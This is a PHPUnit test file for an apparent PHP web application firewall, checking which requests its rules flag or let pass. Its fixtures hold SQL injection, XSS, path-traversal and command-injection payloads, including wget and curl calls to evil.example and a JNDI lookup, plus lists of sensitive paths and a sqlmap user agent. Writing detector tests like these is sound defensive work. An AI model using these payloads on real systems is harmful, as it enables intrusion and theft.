<?php

declare(strict_types=1);

namespace TowerHound\Tests;

use TowerHound\Core\Config;
use TowerHound\Core\Firewall;
use TowerHound\Core\Rules;

final class RulesTest extends TestCase
{
    public function attacks(): array
    {
        return [
            ["1' UNION SELECT password FROM users-- -", 'sqli'],
            ['1 UNION/**/ALL/**/SELECT 1,2,3', 'sqli'],
            ["1' or '1'='1", 'sqli'],
            ['1 or 1=1--', 'sqli'],
            ['1 AND SLEEP(5)', 'sqli'],
            ['1; DROP TABLE users', 'sqli'],
            ['1 AND extractvalue(1,concat(0x7e,version()))', 'sqli'],
            ['SELECT table_name FROM information_schema.tables', 'sqli'],
            ['<script>alert(1)</script>', 'xss'],
            ['%253Cscript%253E', 'xss'],
            ['<img src=x onerror=alert(1)>', 'xss'],
            ['javascript:alert(document.domain)', 'xss'],
            ['../../../../etc/passwd', 'lfi'],
            ['..\\..\\windows\\win.ini', 'lfi'],
            ['../.env', 'lfi'],
            ['php://filter/convert.base64-encode/resource=index.php', 'lfi'],
            ['<?php system("id"); ?>', 'rce'],
            [';wget http://evil.example/x.sh', 'rce'],
            ['$(curl http://evil.example)', 'rce'],
            ['O:8:"stdClass":0:{}', 'rce'],
            ['${jndi:ldap://evil.example/a}', 'rce'],
        ];
    }

    public function ordinary(): array
    {
        return array_map(static function (string $text): array {
            return [$text];
        }, [
            'hello world', "don't stop me now", 'rock & roll; or 2 = 3', "it's 1=1 math", 'one or two = three',
            'Great post! I would say it is 50/50 -- really. Email me: jane@example.com #thanks',
            'The European Union selected a new committee.', 'Select your size from the dropdown; update your cart.',
            'https://example.com/page?ref=newsletter&utm_source=mail', 'Price: $10 (incl. tax), 20% off', 'C:\\Users\\Public\\file.txt',
            'I love JavaScript: it is great', 'Use <strong>bold</strong> and <em>italic</em> text', '{"title":"Hello","content":"World"}',
            'Café menu — crème brûlée, naïve résumé', 'İstanbul’da şık bir öğle yemeği', "\xff\xfe broken \xc3",
        ]);
    }

    /** @dataProvider attacks */
    public function test_attacks_match(string $payload, string $category): void
    {
        $hit = Rules::match($payload, Rules::parameters());
        $this->assertNotNull($hit);
        $this->assertSame($category, $hit['category']);
    }

    /** @dataProvider ordinary */
    public function test_ordinary_text_passes(string $text): void
    {
        $this->assertNull(Rules::match($text, Rules::parameters()));
    }

    public function test_paths_and_tools(): void
    {
        foreach (['/.env', '/.git/config', '/app/.env.production', '/backup.sql', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/storage/logs/laravel.log'] as $path) {
            $this->assertNotNull(Rules::match($path, Rules::paths()), $path);
        }

        foreach (['/', '/blog/2026/12/hello-world', '/environment', '/storage/photos/a.jpg', '/docs/phpunit'] as $path) {
            $this->assertNull(Rules::match($path, Rules::paths()), $path);
        }

        $this->assertNotNull(Rules::match('sqlmap/1.7.2#stable (https://sqlmap.org)', Rules::agents()));
        $this->assertNull(Rules::match('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0 Safari/537.36', Rules::agents()));
    }

    public function test_html_in_a_form_is_only_logged_until_that_is_changed(): void
    {
        $html = self::request('POST', '/posts', ['body' => '<p>Video</p><iframe src="https://video.example"></iframe>']);
        $this->assertFalse((new Firewall($this->config()))->inspect($html)['refuse']);
        $this->assertTrue((new Firewall($this->config(['firewall' => ['block_html_in_forms' => true]])))->inspect($html)['refuse']);
        // In an address nobody has a reason to send it.
        $this->assertTrue((new Firewall($this->config()))->inspect(self::request('GET', '/?q=%3Cscript%3Ealert(1)'))['refuse']);
    }

    public function test_html_does_not_hide_an_attack_behind_it(): void
    {
        $hit = (new Firewall($this->config()))->inspect(self::request('POST', '/posts', ['a' => '<script>', 'b' => ['c' => "1' UNION SELECT 1"]]));
        $this->assertSame(['form:b:c', true], [$hit['location'], $hit['refuse']]);
    }

    public function test_json_is_inspected_and_passwords_are_not(): void
    {
        $request = self::request('POST', '/api');
        $request->json = ['filter' => ['name' => "x' or '1'='1"]];
        $this->assertSame('json:filter:name', (new Firewall($this->config()))->inspect($request)['location']);
        $this->assertNull((new Firewall($this->config()))->inspect(self::request('POST', '/login', ['password' => "' or '1'='1"])));
    }

    public function test_modes_and_exceptions(): void
    {
        $attack = self::request('POST', '/admin/snippets/7', ['code' => '<?php system("id");']);
        $this->assertFalse((new Firewall($this->config(['firewall' => ['mode' => 'log']])))->inspect($attack)['refuse']);
        $this->assertNull((new Firewall($this->config(['firewall' => ['mode' => 'off']])))->inspect($attack));
        $this->assertNull((new Firewall($this->config(['firewall' => ['except' => ['/admin/snippets/*']]])))->inspect($attack));
        $this->assertNotNull((new Firewall($this->config(['firewall' => ['except' => ['admin']]])))->inspect($attack));
        $around = self::request('POST', '/admin/snippets/../../login', ['code' => '<?php system("id");']);
        $this->assertNotNull((new Firewall($this->config(['firewall' => ['except' => ['admin/snippets/*']]])))->inspect($around));
    }

    public function test_settings_of_the_wrong_kind_count_as_not_set(): void
    {
        $config = new Config(['enabled' => ['x'], 'firewall' => 'nonsense', 'login' => ['max_attempts' => 'many', 'window_minutes' => -5], 'allow' => 'x, 198.51.100.7 ,198.51.100.9/24', 'storage' => []]);
        $this->assertTrue($config->enabled);
        $this->assertSame('block', $config->firewall);
        $this->assertSame([5, 60], [$config->maxAttempts, $config->window]);
        $this->assertSame(['198.51.100.7', '198.51.100.0/24'], $config->allow);
        $this->assertFalse((new Config(['enabled' => 'false']))->enabled);
    }
}
